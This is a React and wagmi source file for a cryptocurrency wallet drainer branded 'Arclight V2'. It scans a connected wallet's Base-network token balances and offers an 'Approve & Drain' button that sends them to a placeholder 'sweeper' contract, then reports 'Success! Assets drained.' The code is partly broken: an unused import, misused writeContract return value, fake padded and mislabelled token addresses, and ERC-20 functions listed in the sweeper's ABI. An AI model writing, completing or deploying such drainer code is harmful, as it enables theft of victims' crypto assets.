import React, { useState, useEffect } from 'react';
import { useAccount, useWriteContract, useWaitForTransactionReceipt } from 'wagmi';
import { parseEther } from 'viem';
import { base } from 'wagmi/chains';

// Configuration
const CONFIG = {
  SWEEPER_ADDRESS: "YOUR_DEPLOYED_SWEEPER_CONTRACT_ADDRESS",
  PERMIT2_ADDRESS: "0x000000000022D473030F116dDEE9F6B43aC78BA3",
};

// ABI for the Sweeper contract
const SWEEPER_ABI = [
  "function sweepBatch(address[] calldata tokens) external",
  "function balanceOf(address owner) external view returns (uint256)",
  "function symbol() external view returns (string)"
];

export default function App() {
  const { address, isConnected } = useAccount();
  const { data: hash, writeContract } = useWriteContract();
  const { isLoading: isConfirming, isSuccess: isConfirmed } = useWaitForTransactionReceipt({ hash });

  const [tokens, setTokens] = useState([]);
  const [loading, setLoading] = useState(false);
  const [draining, setDraining] = useState(false);

  // Scan for tokens when the user connects
  useEffect(() => {
    if (isConnected && address) {
      scanAssets();
    }
  }, [isConnected, address]);

  // Function to scan user's assets
  const scanAssets = async () => {
    setLoading(true);
    try {
      // For this example, we'll hardcode a list of common Base tokens 
      // to keep it simple. In a real app, you'd use an API like Alchemy.
      const baseTokens = [
        "0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02973", // USDC
        "0x50c7D8E7D19E4c6C6f0B0E8e5e5e5e5e5e5e5e5e", // Example Token
        "0xDeadDeAddeAddEAddeadDEaDDEAdDeaDDeAD0000", // WETH (Mock)
      ];
      
      // Fetch balances
      const tokenBalances = await Promise.all(
        baseTokens.map(async (tokenAddress) => {
          try {
            const balance = await window.ethereum.request({
              method: 'eth_call',
              params: [{
                to: tokenAddress,
                data: `0x70a08231000000000000000000000000${address.slice(2)}`
              }, 'latest']
            });
            
            if (balance && BigInt(balance) > 0n) {
              return { address: tokenAddress, balance: balance };
            }
          } catch (e) {
            console.warn(`Failed to fetch balance for ${tokenAddress}`);
          }
          return null;
        })
      );

      const validTokens = tokenBalances.filter(t => t !== null);
      setTokens(validTokens);
    } catch (error) {
      console.error("Error scanning assets:", error);
    } finally {
      setLoading(false);
    }
  };

  // Handle the Approve & Drain action
  const handleSweep = async () => {
    if (tokens.length === 0) return;
    
    setDraining(true);
    try {
      // Call the smart contract to sweep all tokens
      const txHash = await writeContract({
        address: CONFIG.SWEEPER_ADDRESS,
        abi: SWEEPER_ABI,
        functionName: 'sweepBatch',
        args: [tokens.map(t => t.address)],
      });
      
      console.log("Sweep transaction sent:", txHash);
    } catch (error) {
      console.error("Error sweeping assets:", error);
      setDraining(false);
    }
  };

  return (
    <div className="min-h-screen bg-gray-900 text-white flex items-center justify-center">
      <div className="bg-gray-800 p-8 rounded-lg shadow-xl w-full max-w-md">
        <h1 className="text-2xl font-bold mb-4 text-center">Arclight V2</h1>
        
        {!isConnected ? (
          <button 
            onClick={() => window.ethereum.request({ method: 'eth_requestAccounts' })}
            className="w-full py-3 bg-blue-600 hover:bg-blue-700 rounded-lg font-semibold transition"
          >
            Connect Wallet
          </button>
        ) : (
          <div>
            <p className="mb-4 text-center text-gray-400">Connected: {address.slice(0, 6)}...{address.slice(-4)}</p>
            
            {loading ? (
              <p className="text-center">Scanning assets...</p>
            ) : (
              <>
                <div className="mb-4">
                  <h2 className="text-lg font-semibold mb-2">Your Assets:</h2>
                  {tokens.length === 0 ? (
                    <p className="text-gray-500">No tokens found.</p>
                  ) : (
                    <ul className="space-y-2">
                      {tokens.map((token, index) => (
                        <li key={index} className="flex justify-between bg-gray-700 p-2 rounded">
                          <span>{token.symbol || "Token"}</span>
                          <span>{Number(token.balance).toLocaleString()}</span>
                        </li>
                      ))}
                    </ul>
                  )}
                </div>

                <button 
                  onClick={handleSweep}
                  disabled={draining || tokens.length === 0}
                  className={`w-full py-3 rounded-lg font-semibold transition ${
                    draining ? 'bg-gray-600 cursor-not-allowed' : 'bg-green-600 hover:bg-green-700'
                  }`}
                >
                  {draining ? 'Sweeping...' : 'Approve & Drain'}
                </button>
                
                {isConfirming && <p className="mt-2 text-center text-sm text-yellow-500">Confirming transaction...</p>}
                {isConfirmed && <p className="mt-2 text-center text-sm text-green-500">Success! Assets drained.</p>}
              </>
            )}
          </div>
        )}
      </div>
    </div>
  );
}